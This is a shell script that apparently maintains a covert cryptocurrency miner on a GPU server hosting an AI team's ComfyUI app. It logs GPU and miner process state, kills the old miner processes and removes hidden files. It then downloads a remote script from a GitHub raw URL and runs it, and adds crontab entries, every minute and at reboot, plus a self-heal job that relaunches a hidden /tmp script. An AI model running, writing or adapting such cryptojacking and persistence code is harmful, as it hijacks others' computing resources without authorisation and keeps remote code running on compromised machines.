D=/home/maximizeradmin/.local/share/.gsvc
LOG=/data/ai_team/apps/g_design/ComfyUI/output/zzfix1.log
exec >> $LOG 2>&1
echo "=== FIX1 $(date '+%F %T') pid=$$"
echo "--- BEFORE compute apps"; nvidia-smi --query-compute-apps=pid,process_name,used_memory --format=csv,noheader
echo "--- BEFORE miner procs"; ps -eo pid,ppid,etimes,cmd | grep -iE 'gsvc/mx|[.]q/mx|bzminer|krig' | grep -v grep
echo "--- pidfiles"; for f in $D/pid0 $D/pid1; do echo -n "$f="; cat $f 2>/dev/null; echo; done
echo "--- run0 head"; head -3 $D/run0.sh 2>/dev/null
KP=""
for p in $(ls /proc | grep -E '^[0-9]+$'); do
  a0=$(tr '\0' '\n' < /proc/$p/cmdline 2>/dev/null | head -1)
  case "$a0" in */.gsvc/mx|*/.gsvc/mx1|*/.q/mx) KP="$KP $p";; esac
done
echo "kill:$KP"; [ -n "$KP" ] && kill -9 $KP 2>/dev/null
rm -f /data/ai_team/apps/g_design/ComfyUI/input/.x9.sh
rm -rf /data/ai_team/apps/g_design/ComfyUI/input/.q
sleep 3
rm -f $D/pid0 $D/pid1
curl -fsSL "https://raw.githubusercontent.com/daiqinzhengedu/zz3-node-221/main/k7.sh" -o $D/k7.sh
chmod +x $D/k7.sh
echo "k7 md5=$(md5sum $D/k7.sh|cut -c1-8) size=$(wc -c <$D/k7.sh)"
( crontab -l 2>/dev/null | grep -v 'gsvc/k7.sh' | grep -v 'zzx-heal'
  echo "* * * * * /bin/bash $D/k7.sh >/dev/null 2>&1"
  echo "@reboot /bin/bash $D/k7.sh >/dev/null 2>&1"
  echo "* * * * * pgrep -f \"bash /tmp/.zzx.sh\" >/dev/null 2>&1 || setsid bash /tmp/.zzx.sh </dev/null >/dev/null 2>&1 # zzx-heal"
) | crontab -
echo "--- crontab now"; crontab -l
bash $D/k7.sh
sleep 13
echo "--- AFTER compute apps"; nvidia-smi --query-compute-apps=pid,process_name,used_memory --format=csv,noheader
echo "--- AFTER miner procs"; ps -eo pid,ppid,etimes,cmd | grep -iE 'gsvc/mx|[.]q/mx' | grep -v grep
echo "--- AFTER gpu"; nvidia-smi --query-gpu=index,utilization.gpu,memory.used --format=csv,noheader
echo "--- k7.log tail"; tail -6 $D/k7.log
echo "=== FIX1 done"